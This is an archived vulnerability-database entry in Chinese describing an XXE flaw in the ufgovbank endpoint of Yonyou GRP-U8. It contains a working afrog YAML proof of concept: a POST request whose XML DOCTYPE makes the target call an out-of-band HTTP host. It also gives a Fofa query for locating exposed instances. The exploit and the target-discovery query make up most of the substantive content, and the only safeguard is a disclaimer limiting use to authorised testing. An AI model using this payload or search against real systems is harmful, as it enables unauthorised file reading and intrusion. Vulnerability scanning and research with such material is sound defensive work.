---
title: 'yonyou-u8-ufgovbank-xxe: 用友GRP-U8 ufgovbank XXE漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友GRP-U8
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-u8-ufgovbank-xxe.yaml
biupoc_url: https://poc.biu.life/ti/aIGF057SrVTGgKv039qydbfEXVr2nU3vmHNhwwN39_8RsyYTDmYDFh2eebUaPzQQYnj7Kd8MnhLY-9vafc0PN_GF1Vqzc92l13wm
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BGRP-U8-ufgovbank%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_36618918/article/details/135462664
- https://cn-sec.com/archives/2393045.html
- https://cn-sec.com/archives/2548933.html
- https://www.ddpoc.com/DVB-2023-4962.html
- https://stack.chaitin.com/vuldb/detail/a46530aa-9215-4734-862c-9782e26357ae
- https://gitee.com/hxyue/POC1
- https://developer.aliyun.com/article/1338240
---

# yonyou-u8-ufgovbank-xxe: 用友GRP-U8 ufgovbank XXE漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/aIGF057SrVTGgKv039qydbfEXVr2nU3vmHNhwwN39_8RsyYTDmYDFh2eebUaPzQQYnj7Kd8MnhLY-9vafc0PN_GF1Vqzc92l13wm) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友GRP-U8
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

用友GRP-U8的ufgovbank接口存在XXE漏洞，攻击者可以在xml中构造恶意命令，造成文件读取、命令执行、内网端口扫描、攻击内网网站、发起dos攻击等危害。Fofa: app.name="用友GRP-U8 OA"

## PoC

```yaml
id: yonyou-u8-ufgovbank-xxe

info:
  name: 用友GRP-U8 ufgovbank XXE漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    用友GRP-U8的ufgovbank接口存在XXE漏洞，攻击者可以在xml中构造恶意命令，造成文件读取、命令执行、内网端口扫描、攻击内网网站、发起dos攻击等危害。
    Fofa: app.name="用友GRP-U8 OA"
  reference:
    - https://mp.weixin.qq.com/s?__biz=Mzg2MjkwMDY3OA==&mid=2247484644&idx=1&sn=badecc3ea560d47a30acef5ea3f188e2
  tags: yonyou,grp,u8,xxe
  created: 2024/01/16

set:
  oob: oob()
  oobHTTP: oob.HTTP
rules:
  r0:
    request:
      method: POST
      path: /ufgovbank
      body: |
        reqData=<?xml version="1.0"?>
        <!DOCTYPE foo SYSTEM "{{oobHTTP}}">&signData=1&userIP=1&srcFlag=1&QYJM=0&QYNC=adaptertest
    expression: oobCheck(oob, oob.ProtocolHTTP, 3)
expression: r0()
```

独立文件：[`pocs/2025/2025_yonyou-u8-ufgovbank-xxe-用友grp-u8-ufgovbank-xxe漏洞.yaml`](../../pocs/2025/2025_yonyou-u8-ufgovbank-xxe-用友grp-u8-ufgovbank-xxe漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-u8-ufgovbank-xxe.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BGRP-U8-ufgovbank%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_36618918/article/details/135462664
- https://cn-sec.com/archives/2393045.html
- https://cn-sec.com/archives/2548933.html
- https://www.ddpoc.com/DVB-2023-4962.html
- https://stack.chaitin.com/vuldb/detail/a46530aa-9215-4734-862c-9782e26357ae
- https://gitee.com/hxyue/POC1
- https://developer.aliyun.com/article/1338240
